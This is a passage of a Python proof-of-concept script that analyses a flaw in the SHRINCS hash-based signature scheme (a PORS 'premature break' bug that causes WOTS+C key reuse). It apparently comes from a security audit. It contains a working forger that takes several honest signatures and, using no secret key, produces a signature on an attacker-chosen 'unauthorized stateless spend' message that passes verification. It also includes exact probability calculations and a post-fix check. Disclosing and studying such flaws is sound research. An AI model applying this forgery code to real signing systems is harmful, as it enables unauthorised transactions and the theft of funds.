    "e293584f5e8210510085926afdc43405a373ffa14e408438a91cceecdd76452e"
    "76ba69b92bf35fdd26fd131f8aa42b56d88f6518811e1dbf1edcbf59bb6326ae"
    "3c6d3b63e0e072c24525c87b696176854d999568277fdbb50b0404a50fb06fa9"
    "b4aca2f98178426b2afd77091650dd108b0553f307f26ca0c35ce4c8cc5ae748"
    "7039f9ceccd19a59af70c224bcada26b4a2bdab667e85aef6cb9b9fadd22d2b3"
    "942b70569bf02da4ad93f0313c772811a01ea4a346afaabfe018bcb72fa594ee"
    "2ca77a935aabad930c0407a4126ea33b23db0fcd7814de559d45bc8ea4afa50e"
    "69add15172258713f93dc4471d356b2f93d7524f28c175e109dfce15b162c169"
    "95230ec89bbcfa26e4c9f853464b3fd2b8802f7bffa85e054066de13362a7541"
    "fb6df370e8b9b829684887b213553bb220e1d1ee29d40d60abb43d5fdd783285"
    "806903f52de657c9147c52ab3ac2f8cd33fd1bbffa7022720872e971c1b0b522"
    "c19418dd180f0c57b2642fc1cf6359167b6f09a00d788ef131b23ada105a6caa"
    "b4eb7599a74c3cb64105ed96a51ed83cbfe91c0e68ad94799e30da9842e941d9"
    "8db025668dc54937b206f7f3d53cd55c157e3a0ba79253248670e419d8c6be57"
    "3e51d7c04a674aee6d9a09f931948b5eb36cd0bfbe8f2cd920396e8846250264"
    "d612e15643796c390753cbd0621408915060d1bccc98553b7c543efc15d57dc6"
    "951efc565793d06b5e3e3b68dc5ca62bf3b25bc4eca16e0a08f15aef58da85fd"
    "e37e2a149f8efa425d598d7ca794341da6c2f958366f2bfd7585ab98140d52c3"
    "04bc1ae7720fc1e5f1d7e05e818bfe78081b7be3ed53ba4326df1f2812ebfebc"
    "323d62ecce04d462e9bb04826e995d6b1c66534c50f3ee738f8e5d6c8ec0361d"
    "6874146f0101a98670c612a9b8bd2117223074bc7a9e9aef874fe72c9d57bfa9"
    "d5f7519a010623bbf9b58448e8df5926648a23a7dbf1b906d777c5cf8f4c76e7"
    "5c3254c44350b4990bf2468a67e063b3f874ac77c8adefdd805fbdfd20c5656e"
    "a5b01a72d1fa59d6a5301d65eccbf0b09bc4fd59901633355baa25a6db8bb621"
    "1050aeb905e3c968b78eaf2bfd99678ed0509d4f14f43340e5404e4df4809db2"
    "a506445815dd3ffed3dc8d79b0be33b85b237091b1a787a7c4999997b87a9189"
    "207f705906cf54bf564f84ca04d4ee166ed9ede8df562ef6a1fe46a2778343f9"
    "49fd1e5a4e66364ddd0748f118fdc6fe57ea4ae4f201d7ec7024475af4dd8fbf"
    "a1acf3fa59817d0a095cb28880a47456e2c755ebaaed48072ef76ed97e5c74eb"
    "d7f3fe8c14fdcac98e3c7a6201714a6875cf1b35e87bb7a29228715c94e21f4d"
    "964129755f8857a59b2f5f0df868a2520101d949f0587cff5e2fbee765b579fb"
    "2fadf9cf15c58dd7c561f33956a8a7d601004c137fbf7a7853e0461b028766ce"
    "f6402d1f0c41323b8f0e9f12fbc0f93fb43be256f01e4b383a94694c2b10f753"
    "5ec3ba4c3a207665257b52420a15264440d351443cb633826780a7379fd1c316"
    "e113359dea5da0e4f25590ae4797168f382cfbe0edeaddc2bdb875c33604261a"
    "706f01c58b1cf8de8e3ec5cd919a4148d4a73bd4e03c638c644deba0aed5c120"
    "4c0f204842f197e6c532002e3b7333b59b1ff5bb5a1c4950932c1445c1238967"
    "eb10c7a1474f853d8e8580ba21f2f4b3d605e37a3998ff9be223f1f100d6719b"
    "aa0dfa1e772ca7b843bb7eac47175168679a3821764e40e1b3e379b34bf86a20"
    "afdac987091b0b9463f760b17dd53ac2ea8e43a2c1b9f945d987b2186e4caba8"
    "dd3267f62e101cc06c38f809230e0c58f77e8d25f89b5f8ca0b212b4dc71d292"
    "f84a71415535fb6eb798c5ed051706522f4a0c91402b2406a0f5ada476e75d3b"
    "dff88b1b065c8d09d165116d61d976771952b976e82c1a6aa89400e5100604ae"
    "be82364335725a41d5f711b875e2226e8daece350c00c41f4d8bb7b4b5667df2"
    "3e4cab1f1429f0c7e080c1f876f729cdc4e9f26aca3870079dd8325096fa7e49"
    "ee9ebfe8634239a31ddb8a24a29a36af72086558459dd69a02e4c9b01fabaf4d"
    "83627da6a9166fc1a526fad90b2a3e1a18e4f88310298f84f039fe0ae099afe9"
    "e0d9518e9482eddd072cb8b181fdabc2ccbc17fd4e6e129766a07e7829aab5be"
    "3ac1b8fad592af730d15965cf861014e0dd92eba453d32a4d680b15319967c3e"
    "4c68561864391a16d0e8ca25c2ed43cd65c15cfa14a6892941a32d05bbe84ea9"
    "e3ab1b617ee7b5190ece57e779fc0a1e3fbdcdda424afa9770b5b8c00c187225"
    "1ea4c0c001a3876cb06fde2b2103a06bd9899208e01167e517d1426b41764dfe"
    "bae47ccdd8cfb16d05131381cff7d13b9c4a445900f7a4518f16d713afe6968c"
    "70628efc0b4fce3917a37196199cc7cf352ee5f98d7b48ca1688220041ac6088"
    "e29cca97f357d6e43751eab96322002670d55fd95a0ad2e5d8fdbe1984b15648"
    "27d10ec8eee11820df2a7781713151334923fcf482071c44c1991df5d68b1aa9"
    "202cd9597d974916ad38c4a560930062dc8e8f71f0b54a36a36c81cd5ed80bb2"
    "734d09b2d65f46d967d6976ea3041687ca2b185c4d8db7ce9167c81d465f0aae"
    "23922a09f04ef2b801eabd80992fb694403c98dad2c3bdae65dc6134550cef82"
    "63d653a7ed4e49ca"
)


def verify_stateless_vector(
    p: Params, msg: bytes, pk: bytes, sig: bytes, early_break_pk: bool, allow_flat_overrun: bool = False
) -> dict:
    assert len(sig) == p.SL_SIZE
    pk_seed = pk[: p.N]
    pk_root = pk[p.N : 2 * p.N]
    sf = sig[: p.N]
    pors_sig = sig[p.N : p.N + p.PORS_SIGN_LEN]
    r = pors_sig[: p.R_LEN]
    base_ctx = make_base_ctx(pk_seed)

    adrs = bytearray(32)
    set_type_clear(adrs, ADRS_SL_H_MSG)
    digest = h32(base_ctx, adrs, r, pk_root, msg)
    indices, xof = pors_msg_to_indices(p, digest, adrs, base_ctx)

    A_bug, break_h = pors_octopus_eval(p.T, p.B, indices, early_break=True)
    A_true, _ = pors_octopus_eval(p.T, p.B, indices, early_break=False)

    tree_idx, leaf_idx = parse_idx(p, xof)
    set_layer(adrs, 0)
    set_tree(adrs, 0, tree_idx[0] * (1 << p.H_PRIME) + leaf_idx[0])

    buf = sig[p.N :] if allow_flat_overrun else pors_sig
    pors_pk, root_node, pk_break_h, final_off = pors_pk_from_sig(
        p, buf, indices, base_ctx, adrs, early_break=early_break_pk
    )

    cur_msg = pors_pk
    off = p.N + p.PORS_SIGN_LEN
    for layer in range(p.D):
        xmss_sig = sig[off : off + p.XMSS_SIGN_LEN]
        off += p.XMSS_SIGN_LEN
        wots_sig = xmss_sig[: p.WOTS_SIGN_LEN]
        auth = xmss_sig[p.WOTS_SIGN_LEN :]
        set_layer(adrs, layer)
        set_tree(adrs, 0, tree_idx[layer])
        nxt = xmss_pk_from_sig(p, wots_sig, auth, cur_msg, base_ctx, adrs, leaf_idx[layer])
        if nxt is None:
            return {
                "valid": False,
                "reason": f"layer {layer} WOTS+C digest invalid",
                "indices": indices,
                "A_bug_len": len(A_bug),
                "A_true_len": len(A_true),
                "break_h": break_h,
                "dropped_nodes": A_true[len(A_bug) :],
                "tree_idx": tree_idx,
                "leaf_idx": leaf_idx,
                "root_node": root_node.hex(),
                "pors_pk": pors_pk.hex(),
                "final_offset": final_off,
            }
        cur_msg = nxt

    sl = cur_msg
    set_layer(adrs, 0)
    set_tree(adrs, 0, 0)
    set_type_clear(adrs, ADRS_ROOT)
    expected_root = h16(base_ctx, adrs, sf, sl)
    return {
        "valid": expected_root == pk_root,
        "indices": indices,
        "A_bug_len": len(A_bug),
        "A_true_len": len(A_true),
        "break_h": break_h,
        "dropped_nodes": A_true[len(A_bug) :],
        "tree_idx": tree_idx,
        "leaf_idx": leaf_idx,
        "root_node": root_node.hex(),
        "pors_pk": pors_pk.hex(),
        "expected_root": expected_root.hex(),
        "pk_root": pk_root.hex(),
        "final_offset": final_off,
    }


# ---------------------------------------------------------------------------
# Part C: Clean-Room WOTS+C Reuse & EUF-CMA Forgery (WITH FND-002081 FIXED)
# ---------------------------------------------------------------------------

def exact_wots_forge_prob(W: int, L: int, SWN: int, min_d: List[int]) -> float:
    """
    Exact probability Pr[sum(Z) == SWN and Z_i >= min_d[i] for all i] for uniform
    Z in {0..W-1}^L via exact 1D polynomial convolution (integer DP).
    """
    rem = SWN - sum(min_d)
    if rem < 0:
        return 0.0
    dp = [0] * (rem + 1)
    dp[0] = 1
    for m in min_d:
        cap = (W - 1) - m
        # Sliding-window prefix sum for convolution with (1 + x + ... + x^cap)
        nxt = [0] * (rem + 1)
        win = 0
        for s_val in range(rem + 1):
            win += dp[s_val]
            if s_val - cap - 1 >= 0:
                win -= dp[s_val - cap - 1]
            nxt[s_val] = win
        dp = nxt
    return dp[rem] / (W ** L)


def forge_wots_from_sigs(
    p: Params,
    sigs: List[bytes],
    digits_list: List[List[int]],
    base_ctx,
    layer: int,
    tree_addr: int,
    kp: int,
    target_generator,
) -> Tuple[bytes, bytes, int, List[int], int]:
    """
    Zero-secret-key WOTS+C forger: given r >= 2 valid internal WOTS+C signatures
    under the same keypair (layer, tree_addr, kp) on distinct digests, computes
    min_i = min_j d_j[i] and grinds (target_msg, ctr*) until sum(d*) == SWN and
    d*[i] >= min_i for all i, then hashes forward from the lowest revealed node.
    """
    min_d = [min(ds[i] for ds in digits_list) for i in range(p.L)]
    min_nodes: List[bytes] = []
    for i in range(p.L):
        best_j = min(range(len(sigs)), key=lambda j: digits_list[j][i])
        off = p.R_LEN + 4 + i * p.N
        min_nodes.append(sigs[best_j][off : off + p.N])

    adrs = bytearray(32)
    set_layer(adrs, layer)
    set_tree(adrs, 0, tree_addr)
    set_type_clear(adrs, ADRS_SL_WOTS_GRIND)
    set_kp(adrs, kp)
    base_grind = base_ctx.copy()
    base_grind.update(adrs)

    attempts = 0
    for target_msg, _payload in target_generator():
        ctx_m = base_grind.copy()
        ctx_m.update(target_msg)
        for ctr in range(4096):
            attempts += 1
            c = ctx_m.copy()
            c.update(struct.pack(">I", ctr))
            res = c.digest()[:16]
            if p.W == 256 and p.L == 16:
                if sum(res) != p.SWN:
                    continue
                digits = list(res)
            else:
                digits = base_w(p, res)
                if sum(digits) != p.SWN:
                    continue
            if all(digits[i] >= min_d[i] for i in range(p.L)):
                forged = bytearray(b"\x00" * p.R_LEN)
                forged.extend(struct.pack(">I", ctr))
                for i in range(p.L):
                    set_layer(adrs, layer)
                    set_tree(adrs, 0, tree_addr)
                    set_type_clear(adrs, ADRS_SL_WOTS_HASH)
                    set_kp(adrs, kp)
                    set_chain(adrs, i)
                    stepped = wots_chain(
                        min_nodes[i], min_d[i], digits[i] - min_d[i], base_ctx, adrs
                    )
                    forged.extend(stepped)
                return bytes(forged), target_msg, ctr, digits, attempts
    raise RuntimeError("Forge search exhausted")


def demo_full_shrincs_b_wots_reuse() -> None:
    print("\n=== PART C1: FULL SHRINCS-B / SHRINCS-L WOTS+C REUSE & ZERO-SK FORGERY ===")
    print("Scenario: FND-002081 FIXED (identical PORS ADRS for sign & verify), leaf (tree=0, kp=0)")
    p = SHRINCS_B
    sk_seed = hashlib.sha256(b"cleanroom-bug8-sk-seed").digest()[:16]
    sk_prf = hashlib.sha256(b"cleanroom-bug8-sk-prf").digest()[:16]
    pk_seed = hashlib.sha256(b"cleanroom-bug8-pk-seed").digest()[:16]
    base_ctx = make_base_ctx(pk_seed)

    # Construct genuine PORS_TREE spine nodes (22,0) -> (23,0) -> (24,0) under identical ADRS (layer=0, tree=0)
    pors_adrs = bytearray(32)
    set_layer(pors_adrs, 0)
    set_tree(pors_adrs, 0, 0)
    node_22_0 = hashlib.sha256(b"cleanroom-node-22-0").digest()[:16]
    node_22_1 = hashlib.sha256(b"cleanroom-node-22-1").digest()[:16]
    node_23_1 = hashlib.sha256(b"cleanroom-node-23-1").digest()[:16]

    set_type_clear(pors_adrs, ADRS_PORS_TREE)
    set_kp(pors_adrs, 0)
    set_height(pors_adrs, 23)
    set_index(pors_adrs, 0)
    node_23_0 = h16(base_ctx, pors_adrs, node_22_0, node_22_1)

    set_type_clear(pors_adrs, ADRS_PORS_TREE)
    set_kp(pors_adrs, 0)
    set_height(pors_adrs, 24)
    set_index(pors_adrs, 0)
    node_24_0 = h16(base_ctx, pors_adrs, node_23_0, node_23_1)

    set_type_clear(pors_adrs, ADRS_PORS_PK)
    pors_pk_h24 = h16(base_ctx, pors_adrs, node_24_0)
    pors_pk_h23 = h16(base_ctx, pors_adrs, node_23_0)
    pors_pk_h22 = h16(base_ctx, pors_adrs, node_22_0)
    assert len({pors_pk_h24, pors_pk_h23, pors_pk_h22}) == 3

    # Sign all 3 distinct pors_pk digests with the SAME SHRINCS-B layer-0 WOTS+C keypair (0, 0, 0)
    w_adrs = bytearray(32)
    set_layer(w_adrs, 0)
    set_tree(w_adrs, 0, 0)
    true_wots_pk = wots_pk_gen(p, sk_seed, base_ctx, w_adrs, 0)

    sig1, ctr1, d1 = wots_sign_internal(p, pors_pk_h24, sk_seed, sk_prf, pk_seed, base_ctx, w_adrs, 0)
    sig2, ctr2, d2 = wots_sign_internal(p, pors_pk_h23, sk_seed, sk_prf, pk_seed, base_ctx, w_adrs, 0)
    sig3, ctr3, d3 = wots_sign_internal(p, pors_pk_h22, sk_seed, sk_prf, pk_seed, base_ctx, w_adrs, 0)
    assert wots_pk_from_sig_internal(p, sig1, pors_pk_h24, base_ctx, w_adrs, 0) == true_wots_pk
    assert wots_pk_from_sig_internal(p, sig2, pors_pk_h23, base_ctx, w_adrs, 0) == true_wots_pk
    assert wots_pk_from_sig_internal(p, sig3, pors_pk_h22, base_ctx, w_adrs, 0) == true_wots_pk

    min2 = [min(a, b) for a, b in zip(d1, d2)]
    min3 = [min(a, b, c) for a, b, c in zip(d1, d2, d3)]
    prob2 = exact_wots_forge_prob(p.W, p.L, p.SWN, min2)
    prob3 = exact_wots_forge_prob(p.W, p.L, p.SWN, min3)
    print(f"  pors_pk(H=24)      = {pors_pk_h24.hex()}  (ctr1={ctr1}, sum={sum(d1)})")
    print(f"  pors_pk(H=23)      = {pors_pk_h23.hex()}  (ctr2={ctr2}, sum={sum(d2)})")
    print(f"  pors_pk(H=22)      = {pors_pk_h22.hex()}  (ctr3={ctr3}, sum={sum(d3)})")
    print(f"  true WOTS+C pk     = {true_wots_pk.hex()}")
    print(f"  After 2 heights (H=24,23): sum(min2)={sum(min2)}, exact per-hash forge prob = {prob2:.4e} (E[hashes] = 2^{math.log2(1/prob2):.2f})")
    print(f"  After 3 heights (H=24,23,22): sum(min3)={sum(min3)}, exact per-hash forge prob = {prob3:.4e} (E[hashes] = 2^{math.log2(1/prob3):.2f})")

    # Also compute exact SHRINCS-L (W=4, L=64, SWN=140) per-hash forge prob after 2 and 3 heights
    _, _, dl1 = wots_sign_internal(SHRINCS_L, pors_pk_h24, sk_seed, sk_prf, pk_seed, base_ctx, bytearray(w_adrs), 0)
    _, _, dl2 = wots_sign_internal(SHRINCS_L, pors_pk_h23, sk_seed, sk_prf, pk_seed, base_ctx, bytearray(w_adrs), 0)
    _, _, dl3 = wots_sign_internal(SHRINCS_L, pors_pk_h22, sk_seed, sk_prf, pk_seed, base_ctx, bytearray(w_adrs), 0)
    minl2 = [min(a, b) for a, b in zip(dl1, dl2)]
    minl3 = [min(a, b, c) for a, b, c in zip(dl1, dl2, dl3)]
    probl2 = exact_wots_forge_prob(SHRINCS_L.W, SHRINCS_L.L, SHRINCS_L.SWN, minl2)
    probl3 = exact_wots_forge_prob(SHRINCS_L.W, SHRINCS_L.L, SHRINCS_L.SWN, minl3)
    print(f"  SHRINCS-L (W=4,L=64,SWN=140) 2 heights: sum(min)={sum(minl2)}, E[hashes] = 2^{math.log2(1/probl2):.2f}")
    print(f"  SHRINCS-L (W=4,L=64,SWN=140) 3 heights: sum(min)={sum(minl3)}, E[hashes] = 2^{math.log2(1/probl3):.2f}")

    def target_gen():
        i = 0
        while True:
            yield hashlib.sha256(b"attacker-pors-pk-" + struct.pack(">I", i)).digest()[:16], i
            i += 1

    t0 = time.perf_counter()
    forged_sig, forged_pk_digest, ctr_f, d_f, attempts = forge_wots_from_sigs(
        p, [sig1, sig2, sig3], [d1, d2, d3], base_ctx, 0, 0, 0, target_gen
    )
    dt = time.perf_counter() - t0
    rec_pk = wots_pk_from_sig_internal(p, forged_sig, forged_pk_digest, base_ctx, w_adrs, 0)
    assert rec_pk == true_wots_pk
    assert forged_pk_digest not in (pors_pk_h24, pors_pk_h23, pors_pk_h22)
    print(f"  [LIVE FORGERY on full SHRINCS-B WOTS+C (r=3 heights)]:")
    print(f"    FORGED pors_pk*   = {forged_pk_digest.hex()}  (ctr*={ctr_f}, attempts={attempts:,}, {dt:.2f}s)")
    print(f"    forged digits d*  = {d_f}  (sum={sum(d_f)}, all d*[i] >= min3[i]: {all(a>=b for a,b in zip(d_f, min3))})")
    print(f"    recovered WOTS pk = {rec_pk.hex()}  (MATCHES true WOTS+C pk: {rec_pk == true_wots_pk})")


def demo_e2e_scaled_euf_cma_forgery() -> None:
    print("\n=== PART C2: END-TO-END CLEAN-ROOM STATELESS SHRINCS EUF-CMA FORGERY (FND-002081 FIXED) ===")
    p = DEMO_SCALED
    sk_seed = hashlib.sha256(b"cleanroom-e2e-sk-seed").digest()[:16]
    sk_prf = hashlib.sha256(b"cleanroom-e2e-sk-prf").digest()[:16]
    pk_seed = hashlib.sha256(b"cleanroom-e2e-pk-seed").digest()[:16]
    base_ctx = make_base_ctx(pk_seed)

    # KeyGen: synthetic pk_sf + real top XMSS root pk_sl -> pk_root
    pk_sf = hashlib.sha256(b"cleanroom-e2e-pk-sf").digest()[:16]
    adrs = bytearray(32)
    set_layer(adrs, p.D - 1)
    set_tree(adrs, 0, 0)
    _, pk_sl = xmss_sign_with_root(p, b"\x00" * 16, sk_seed, sk_prf, pk_seed, base_ctx, adrs, 0)
    set_layer(adrs, 0)
    set_tree(adrs, 0, 0)
    set_type_clear(adrs, ADRS_ROOT)
    pk_root = h16(base_ctx, adrs, pk_sf, pk_sl)
    pk = pk_seed + pk_root

    def sign_stateless_fnd2081_fixed(message: bytes, early_break: bool) -> Tuple[bytes, dict]:
        a_grind = bytearray(32)
        set_type_clear(a_grind, ADRS_SL_H_MSG)
        ctr = 0
        while True:
            r = prf_msg(sk_prf, pk_seed, pk_seed, message, True, ctr, p.R_LEN)
            digest = h32(base_ctx, a_grind, r, pk_root, message)
            indices, xof = pors_msg_to_indices(p, digest, bytearray(32), base_ctx)
            A, break_h = pors_octopus_eval(p.T, p.B, indices, early_break=early_break)
            if len(A) <= p.M_MAX:
                break
            ctr += 1

        # FIX FND-002081: set PORS ADRS to hypertree leaf BEFORE pors_sk_gen / pors_treehash
        tree_idx, leaf_idx = parse_idx(p, xof)
        pors_tree_addr = tree_idx[0] * (1 << p.H_PRIME) + leaf_idx[0]
        p_adrs = bytearray(32)
        set_layer(p_adrs, 0)
        set_tree(p_adrs, 0, pors_tree_addr)

        pors_sig = bytearray(r)
        for idx in indices:
            pors_sig.extend(pors_sk_gen(sk_seed, base_ctx, p_adrs, idx))
        for lvl, idx in A:
            pors_sig.extend(pors_treehash(p, sk_seed, base_ctx, p_adrs, lvl, idx))
        pors_sig.extend(b"\x00" * ((p.M_MAX - len(A)) * p.N))
        assert len(pors_sig) == p.PORS_SIGN_LEN

        set_layer(p_adrs, 0)
        set_tree(p_adrs, 0, pors_tree_addr)
        pors_pk, root_node, _, _ = pors_pk_from_sig(
            p, bytes(pors_sig), indices, base_ctx, p_adrs, early_break=early_break
        )

        cur_msg = pors_pk
        ht_sig = bytearray()
        for layer in range(p.D):
            x_adrs = bytearray(32)
            set_layer(x_adrs, layer)
            set_tree(x_adrs, 0, tree_idx[layer])
            xmss_sig, xroot = xmss_sign_with_root(
                p, cur_msg, sk_seed, sk_prf, pk_seed, base_ctx, x_adrs, leaf_idx[layer]
            )
            ht_sig.extend(xmss_sig)
            cur_msg = xroot

        full_sig = pk_sf + bytes(pors_sig) + bytes(ht_sig)
        return full_sig, {
            "ctr": ctr,
            "indices": indices,
            "break_h": break_h,
            "tree_idx": tree_idx,
            "leaf_idx": leaf_idx,
            "pors_tree_addr": pors_tree_addr,
            "pors_pk": pors_pk,
            "root_node": root_node,
        }

    # Collect honest stateless signatures until one layer-0 leaf has 3 distinct break heights
    by_leaf: Dict[int, Dict[int, Tuple[bytes, bytes, dict]]] = {}
    chosen_leaf = None
    msg_i = 0
    while chosen_leaf is None:
        m = f"honest-tx-{msg_i}".encode()
        sig, meta = sign_stateless_fnd2081_fixed(m, early_break=True)
        v = verify_stateless_vector(p, m, pk, sig, early_break_pk=True)
        assert v["valid"], "Honest signature failed verification!"
        addr = meta["pors_tree_addr"]
        bucket = by_leaf.setdefault(addr, {})
        if meta["break_h"] not in bucket:
            bucket[meta["break_h"]] = (m, sig, meta)
            if len(bucket) == 3:
                chosen_leaf = addr
        msg_i += 1

    entries = [by_leaf[chosen_leaf][h] for h in sorted(by_leaf[chosen_leaf].keys(), reverse=True)]
    t0 = entries[0][2]["tree_idx"][0]
    l0 = entries[0][2]["leaf_idx"][0]
    print(f"  Parameters: T={p.T}, B={p.B}, K={p.K}, M_max={p.M_MAX}, HSL={p.HSL}, D={p.D}, W={p.W}, L={p.L}, SWN={p.SWN}")
    print(f"  Collided layer-0 leaf: leaf_addr={chosen_leaf} (t0={t0}, l0={l0}) after {msg_i} honest signatures")
    w0_off = p.N + p.PORS_SIGN_LEN
    wots_sigs: List[bytes] = []
    wots_digits: List[List[int]] = []
    pors_pks = set()
    for k_i, (m_k, s_k, meta_k) in enumerate(entries, 1):
        pors_pks.add(meta_k["pors_pk"])
        w_k = s_k[w0_off : w0_off + p.WOTS_SIGN_LEN]
        ctr_k = struct.unpack(">I", w_k[p.R_LEN : p.R_LEN + 4])[0]
        w_adrs = bytearray(32)
        set_layer(w_adrs, 0)
        set_tree(w_adrs, 0, t0)
        d_k = wots_digest(p, meta_k["pors_pk"], base_ctx, ctr_k, w_adrs, l0)
        assert d_k is not None
        wots_sigs.append(w_k)
        wots_digits.append(d_k)
        print(f"    Honest sig{k_i}: msg={m_k.decode()!r}, H={meta_k['break_h']}, indices={meta_k['indices']}, pors_pk={meta_k['pors_pk'].hex()}")
    assert len(pors_pks) == 3
    print(f"  Same PORS tree address in sign & verify (FND-002081 FIXED), yet 3 distinct pors_pk digests signed by SAME WOTS+C keypair!")

    # Attacker picks an arbitrary unseen message M* (ZERO secret key used below!)
    m_forged = b"FORGED: unauthorized stateless spend without sk_seed or sk_prf"
    a_hmsg = bytearray(32)
    set_type_clear(a_hmsg, ADRS_SL_H_MSG)
    r_ctr = 0
    while True:
        r_star = hashlib.sha256(b"attacker-R-" + struct.pack(">I", r_ctr)).digest()
        dig_star = h32(base_ctx, a_hmsg, r_star, pk_root, m_forged)
        idx_star, xof_star = pors_msg_to_indices(p, dig_star, bytearray(32), base_ctx)
        A_star, h_star = pors_octopus_eval(p.T, p.B, idx_star, early_break=True)
        t_star, l_star = parse_idx(p, xof_star)
        if len(A_star) <= p.M_MAX and t_star[0] == t0 and l_star[0] == l0:
            break
        r_ctr += 1

    chosen_pors_sig: List[bytes] = []

    def tracking_gen():
        n_idx = 0
        while True:
            dummy_sk0 = hashlib.sha256(b"dummy-pors-" + struct.pack(">I", n_idx)).digest()[:16]
            p_sig = bytearray(r_star)
            p_sig.extend(dummy_sk0)
            p_sig.extend(b"\x11" * ((p.K - 1 + len(A_star)) * p.N))
            p_sig.extend(b"\x00" * ((p.M_MAX - len(A_star)) * p.N))
            pa = bytearray(32)
            set_layer(pa, 0)
            set_tree(pa, 0, chosen_leaf)
            ppk, _, _, _ = pors_pk_from_sig(p, bytes(p_sig), idx_star, base_ctx, pa, early_break=True)
            chosen_pors_sig.clear()
            chosen_pors_sig.append(bytes(p_sig))
            yield ppk, bytes(p_sig)
            n_idx += 1

    t_start = time.perf_counter()
    forged_wots, forged_ppk, ctr_f, d_f, w_attempts = forge_wots_from_sigs(
        p, wots_sigs, wots_digits, base_ctx, 0, t0, l0, tracking_gen
    )
    dt = time.perf_counter() - t_start

    sig_ref = entries[0][1]
    tail_after_wots0 = sig_ref[w0_off + p.WOTS_SIGN_LEN :]
    sig_forged = sig_ref[: p.N] + chosen_pors_sig[0] + forged_wots + tail_after_wots0
    assert len(sig_forged) == p.SL_SIZE

    v_forged = verify_stateless_vector(p, m_forged, pk, sig_forged, early_break_pk=True)
    assert v_forged["valid"], "Forged signature failed verification!"
    print(f"  Forged msg M*      = {m_forged.decode()!r}")
    print(f"  R* search trials   = {r_ctr + 1:,} (landed on t0={t0}, l0={l0}, |A_bug|={len(A_star)}, H*={h_star})")
    print(f"  WOTS+C grind calls = {w_attempts:,} ({dt:.2f}s), ctr*={ctr_f}, pors_pk*={forged_ppk.hex()}")
    print(f"  VerifyStateless(M*, sig_forged, PK) == {v_forged['valid']}  (expected_root={v_forged['expected_root']} == pk_root={v_forged['pk_root']})")

    # Post-fix check: adding `current_lvl == B - 1` (early_break=False) forces identical pors_pk!
    p_adrs_fix = bytearray(32)
    set_layer(p_adrs_fix, 0)
    set_tree(p_adrs_fix, 0, chosen_leaf)
    true_root = pors_treehash(p, sk_seed, base_ctx, p_adrs_fix, p.B, 0)
    set_type_clear(p_adrs_fix, ADRS_PORS_PK)
    true_pors_pk = h16(base_ctx, p_adrs_fix, true_root)
    p_adrs_a = bytearray(32)
    set_layer(p_adrs_a, 0)
    set_tree(p_adrs_a, 0, chosen_leaf)
    for test_idx in ([0, 1, 2], [0, 1, 6], [0, 1, p.T - 1]):
        A_t, _ = pors_octopus_eval(p.T, p.B, test_idx, early_break=False)
        buf = bytearray(b"\x00" * p.R_LEN)
        for ix in test_idx:
            buf.extend(pors_sk_gen(sk_seed, base_ctx, p_adrs_a, ix))
        for lv, ix in A_t:
            buf.extend(pors_treehash(p, sk_seed, base_ctx, p_adrs_a, lv, ix))
        ppk_t, _, ht, _ = pors_pk_from_sig(p, bytes(buf), test_idx, base_ctx, bytearray(p_adrs_a), early_break=False)
        assert ppk_t == true_pors_pk and ht == p.B
    print(f"  POST-FIX CHECK (`current_lvl == B - 1`): all index sets recover identical true_pors_pk ({true_pors_pk.hex()}) -> ZERO WOTS+C reuse!")


def main() -> None:
    print("=========================================================================")
    print("Family B PORS+FP Premature Break Verification (Clean-Room Python 3)")
    print("=========================================================================")

    # --- Part A ---
    print("\n=== PART A: EXACT ARBITRARY-PRECISION TREE DP ===")
    verify_dp_bruteforce(13, 4, 3, 6)
    verify_dp_bruteforce(21, 5, 4, 8)
    print("  [OK] DP verified identically against exhaustive enumeration on (T=13,K=3) and (T=21,K=4).")

    for label, p in [("SHRINCS-B / SHRINCS-L", SHRINCS_B), ("SHRINCS-B32", SHRINCS_B32)]:
        res = exact_pors_dp(p.T, p.B, p.K, p.M_MAX)
        print(f"\n  --- {label}: T={p.T:,}, B={p.B}, s={res['s']:,}, K={p.K}, M_max={p.M_MAX}, HSL={p.HSL} ---")
        print(f"  Total K-subsets C(T,K)                = {res['total_subsets']:,}")
        print(f"  True accepted  (|A_true| <= M_max)    = {res['true_acc']:,}  (p_true = {res['p_true']:.10e}, E[trials] = {1/res['p_true']:,.2f})")
        print(f"  Buggy accepted (|A_bug|  <= M_max)    = {res['bug_acc']:,}  (p_bug  = {res['p_bug']:.10e}, E[trials] = {1/res['p_bug']:,.2f})")
        print(f"  Grinding speedup bias (p_bug/p_true)  = {res['p_bug']/res['p_true']:.6f}x")
        print(f"  Early-break rate Pr[H < B | acc]      = {res['early_rate']*100:.6f}%  ({res['early_acc']:,} / {res['bug_acc']:,})")
        print(f"  False-accept rate Pr[|A_true|>M|acc]  = {res['false_acc_rate']*100:.6f}%  ({res['false_acc_total']:,} / {res['bug_acc']:,})")
        print(f"  Spec-OOB rate Pr[|A_bug|=M & H<B|acc] = {res['spec_oob_rate']*100:.6f}%  ({res['spec_oob_total']:,} / {res['bug_acc']:,})")
        print(f"  Same-leaf distinct-H collision prob   = {res['diff_h_prob']*100:.6f}%  (Pr[H1 != H2 | same leaf])")
        q50 = math.sqrt(2.0 * math.log(2.0) * (1 << p.HSL) / res["diff_h_prob"])
        print(f"  Birthday Q_50 for H1!=H2 on 2^{p.HSL} leaves = {q50:,.1f} stateless signatures")
        print(f"  Conditional break-height distribution Pr[H = h | |A_bug| <= M_max]:")
        for H in sorted(res["bug_acc_by_H"].keys(), reverse=True):
            cnt = res["bug_acc_by_H"][H]
            pct = cnt / res["bug_acc"] * 100.0
            if pct >= 0.0001:
                tag = "FULL ROOT" if H == p.B else f"EARLY (drops {p.B - H} right sibling(s))"
                print(f"    H = {H:2d}: {pct:9.5f}%  ({cnt:,})  [{tag}]")

    # --- Part B ---
    print("\n=== PART B: OFFICIAL COMMITTED PASS VECTOR (PIN-R1-famB-rs SHRINCS-L_pass.rsp count=0) ===")
    v_bug = verify_stateless_vector(
        SHRINCS_L, SHRINCS_L_VEC0_MSG, SHRINCS_L_VEC0_PK, SHRINCS_L_VEC0_SIG, early_break_pk=True
    )
    s_l = SHRINCS_L.T - (1 << (SHRINCS_L.B - 1))
    left_half_leaves = (1 << (SHRINCS_L.B - 2)) + s_l
    print(f"  Sorted K=6 indices   = {v_bug['indices']}")
    print(f"  Leftmost H=23 cutoff = {left_half_leaves:,}  (all 6 indices < cutoff: {all(i < left_half_leaves for i in v_bug['indices'])})")
    print(f"  True Octopus |A_true|= {v_bug['A_true_len']}  (> M_max = {SHRINCS_L.M_MAX}: VIOLATES forced-pruning bound!)")
